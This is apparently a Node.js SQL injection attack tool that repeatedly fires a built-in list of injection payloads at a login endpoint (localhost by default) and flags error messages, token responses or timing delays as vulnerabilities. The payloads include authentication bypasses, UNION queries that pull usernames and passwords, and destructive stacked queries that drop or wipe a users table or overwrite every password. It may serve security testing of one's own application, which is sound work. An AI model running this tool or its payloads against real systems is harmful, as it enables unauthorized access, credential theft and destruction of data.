/**
 * SQL Injection Attack Simulator
 * Sends various SQL injection payloads to test endpoints
 */

const http = require("http");
const url = require("url");

// Configuration
const TARGET_BASE_URL = "http://localhost:4000"; // Base URL of target
const TEST_ENDPOINT = "/api/auth/login"; // Endpoint to test
const CONCURRENT_REQUESTS = 50; // Concurrent requests
const DELAY_BETWEEN_BATCHES = 100; // ms between batches
const CONTINUOUS_MODE = true; // Keep attacking repeatedly until Ctrl+C
const DELAY_BETWEEN_CYCLES = 2000; // ms between attack cycles

// SQL Injection Payloads (Common attack patterns)
const SQL_INJECTION_PAYLOADS = [
	// Classic SQL Injection
	"' OR '1'='1",
	"' OR '1'='1' --",
	"' OR '1'='1' /*",
	"admin' --",
	"admin' #",
	"admin'/*",
	"' or 1=1--",
	"' or 1=1#",
	"' or 1=1/*",
	"') or '1'='1--",
	"') or ('1'='1--",

	// Union-based injection
	"' UNION SELECT NULL--",
	"' UNION SELECT NULL, NULL--",
	"' UNION SELECT NULL, NULL, NULL--",
	"' UNION ALL SELECT NULL--",

	// Boolean-based blind injection
	"' AND '1'='1",
	"' AND '1'='2",
	"' AND 1=1--",
	"' AND 1=2--",

	// Time-based blind injection
	"'; WAITFOR DELAY '00:00:05'--",
	"'; SELECT SLEEP(5)--",
	"' AND SLEEP(5)--",
	"' OR SLEEP(5)--",

	// Error-based injection
	"'",
	"''",
	"'\"",
	"' AND 1=CONVERT(int, (SELECT @@version))--",
	"' AND 1=CAST((SELECT @@version) AS int)--",

	// Stacked queries
	"'; DROP TABLE users--",
	"'; DELETE FROM users--",
	"'; UPDATE users SET password='hacked'--",

	// Authentication bypass
	"admin' OR '1'='1' -- ",
	"admin' OR '1'='1' #",
	"' OR 'x'='x",
	"') OR ('x'='x",
	"' OR 1=1 LIMIT 1--",

	// NoSQL injection (if using MongoDB)
	"{'$gt': ''}",
	"{'$ne': null}",
	"{'$regex': '.*'}",

	// Advanced payloads
	"1' AND '1'='1' UNION SELECT NULL, username, password FROM users--",
	"1' AND '1'='2' UNION SELECT NULL, table_name, NULL FROM information_schema.tables--",
	"admin' AND SUBSTRING(password,1,1)='a'--",
];

// Statistics
let stats = {
	totalRequests: 0,
	successfulRequests: 0,
	failedRequests: 0,
	potentialVulnerabilities: [],
	startTime: null,
	endTime: null,
};

/**
 * Parse target URL
 */
function parseTargetUrl(targetUrl) {
	const parsed = new URL(targetUrl);
	return {
		protocol: parsed.protocol.replace(":", ""),
		hostname: parsed.hostname,
		port: parsed.port || (parsed.protocol === "https:" ? 443 : 80),
		path: parsed.pathname + parsed.search,
	};
}

/**
 * Send HTTP request with SQL injection payload
 */
function sendSQLInjectionRequest(payload, method = "POST") {
	return new Promise((resolve) => {
		const targetUrl = parseTargetUrl(TARGET_BASE_URL + TEST_ENDPOINT);

		// Prepare payload data
		const postData = JSON.stringify({
			email: payload,
			password: payload,
			username: payload,
		});

		const options = {
			hostname: targetUrl.hostname,
			port: targetUrl.port,
			path: targetUrl.path,
			method: method,
			headers: {
				"Content-Type": "application/json",
				"Content-Length": Buffer.byteLength(postData),
				"User-Agent": "SQLInjection-Tester/1.0",
			},
		};

		const startTime = Date.now();
		const req = http.request(options, (res) => {
			let responseData = "";

			res.on("data", (chunk) => {
				responseData += chunk;
			});

			res.on("end", () => {
				const responseTime = Date.now() - startTime;
				stats.totalRequests++;

				// Analyze response for potential vulnerabilities
				const result = analyzeResponse(
					payload,
					res.statusCode,
					responseData,
					responseTime
				);

				if (result.vulnerable) {
					stats.potentialVulnerabilities.push(result);
					console.log(
						`[POTENTIAL VULN] Payload: "${payload}" | Status: ${res.statusCode} | Reason: ${result.reason}`
					);
				}

				stats.successfulRequests++;
				resolve(result);
			});
		});

		req.on("error", (error) => {
			stats.totalRequests++;
			stats.failedRequests++;
			resolve({ vulnerable: false, error: error.message });
		});

		req.setTimeout(10000, () => {
			req.destroy();
			stats.totalRequests++;
			stats.failedRequests++;
			resolve({ vulnerable: false, error: "Timeout" });
		});

		req.write(postData);
		req.end();
	});
}

/**
 * Analyze response for SQL injection vulnerability indicators
 */
function analyzeResponse(payload, statusCode, responseData, responseTime) {
	const result = {
		payload,
		statusCode,
		vulnerable: false,
		reason: "",
		responseTime,
	};

	// Check for SQL error messages
	const sqlErrors = [
		"SQL syntax",
		"mysql_fetch",
		"mysql_query",
		"PostgreSQL",
		"ORA-",
		"SQLServer",
		"Microsoft SQL Native Client",
		"ODBC SQL Server Driver",
		"SQLite",
		"syntax error",
		"unclosed quotation",
		"quoted string not properly terminated",
	];

	for (const error of sqlErrors) {
		if (responseData.toLowerCase().includes(error.toLowerCase())) {
			result.vulnerable = true;
			result.reason = `SQL error message found: ${error}`;
			return result;
		}
	}

	// Check for successful authentication bypass (status 200 with token/success)
	if (
		statusCode === 200 &&
		(responseData.includes("token") || responseData.includes("success"))
	) {
		result.vulnerable = true;
		result.reason = "Possible authentication bypass (200 with token/success)";
		return result;
	}

	// Check for time-based blind SQL injection (response time > 5 seconds)
	if (payload.includes("SLEEP") || payload.includes("WAITFOR")) {
		if (responseTime > 5000) {
			result.vulnerable = true;
			result.reason = `Time-based blind SQLi detected (${responseTime}ms delay)`;
			return result;
		}
	}

	// Check for different response patterns (boolean-based blind)
	if (responseData.length > 0) {
		// Store response patterns for comparison
		result.responseLength = responseData.length;
	}

	return result;
}

/**
 * Print statistics
 */
function printStats() {
	const duration = ((stats.endTime - stats.startTime) / 1000).toFixed(2);
	const requestsPerSec = (stats.totalRequests / duration).toFixed(2);

	console.log("\n" + "=".repeat(70));
	console.log("SQL INJECTION ATTACK SIMULATION - RESULTS");
	console.log("=".repeat(70));
	console.log(`Target: ${TARGET_BASE_URL}${TEST_ENDPOINT}`);
	console.log(`Duration: ${duration}s`);
	console.log(`Total Requests: ${stats.totalRequests}`);
	console.log(`Successful: ${stats.successfulRequests}`);
	console.log(`Failed: ${stats.failedRequests}`);
	console.log(`Requests/sec: ${requestsPerSec}`);
	console.log(
		`Potential Vulnerabilities Found: ${stats.potentialVulnerabilities.length}`
	);
	console.log("=".repeat(70));

	if (stats.potentialVulnerabilities.length > 0) {
		console.log("\nPOTENTIAL VULNERABILITIES:");
		stats.potentialVulnerabilities.forEach((vuln, index) => {
			console.log(`\n${index + 1}. Payload: "${vuln.payload}"`);
			console.log(`   Status: ${vuln.statusCode}`);
			console.log(`   Reason: ${vuln.reason}`);
			console.log(`   Response Time: ${vuln.responseTime}ms`);
		});
	}

	console.log("\n" + "=".repeat(70));
}

/**
 * Main attack function
 */
async function runSQLInjectionAttack() {
	console.log("=".repeat(70));
	console.log("SQL INJECTION ATTACK SIMULATOR");
	console.log("=".repeat(70));
	console.log(`Target: ${TARGET_BASE_URL}${TEST_ENDPOINT}`);
	console.log(`Total Payloads: ${SQL_INJECTION_PAYLOADS.length}`);
	console.log(`Concurrent Requests: ${CONCURRENT_REQUESTS}`);
	console.log(
		`Continuous Mode: ${CONTINUOUS_MODE ? "ON (runs until Ctrl+C)" : "OFF"}`
	);
	console.log("=".repeat(70));
	console.log("\nStarting attack...\n");

	stats.startTime = Date.now();
	let cycleCount = 0;

	do {
		if (cycleCount > 0) {
			console.log(`\n\n--- Starting Attack Cycle ${cycleCount + 1} ---\n`);
			await new Promise((resolve) => setTimeout(resolve, DELAY_BETWEEN_CYCLES));
		}

		// Process payloads in batches
		for (
			let i = 0;
			i < SQL_INJECTION_PAYLOADS.length;
			i += CONCURRENT_REQUESTS
		) {
			const batch = SQL_INJECTION_PAYLOADS.slice(i, i + CONCURRENT_REQUESTS);
			const promises = batch.map((payload) => sendSQLInjectionRequest(payload));

			await Promise.all(promises);

			// Progress indicator
			const progress = Math.min(
				i + CONCURRENT_REQUESTS,
				SQL_INJECTION_PAYLOADS.length
			);
			process.stdout.write(
				`\rCycle ${cycleCount + 1} - Progress: ${progress}/${
					SQL_INJECTION_PAYLOADS.length
				} payloads tested`
			);

			// Small delay between batches
			if (i + CONCURRENT_REQUESTS < SQL_INJECTION_PAYLOADS.length) {
				await new Promise((resolve) =>
					setTimeout(resolve, DELAY_BETWEEN_BATCHES)
				);
			}
		}

		cycleCount++;
	} while (CONTINUOUS_MODE);

	stats.endTime = Date.now();
	console.log("\n");
	printStats();
}

// Handle Ctrl+C gracefully
process.on("SIGINT", () => {
	console.log("\n\nAttack interrupted by user.");
	stats.endTime = Date.now();
	printStats();
	process.exit(0);
});

// Run the attack
runSQLInjectionAttack().catch((error) => {
	console.error("Error during attack:", error);
	process.exit(1);
});
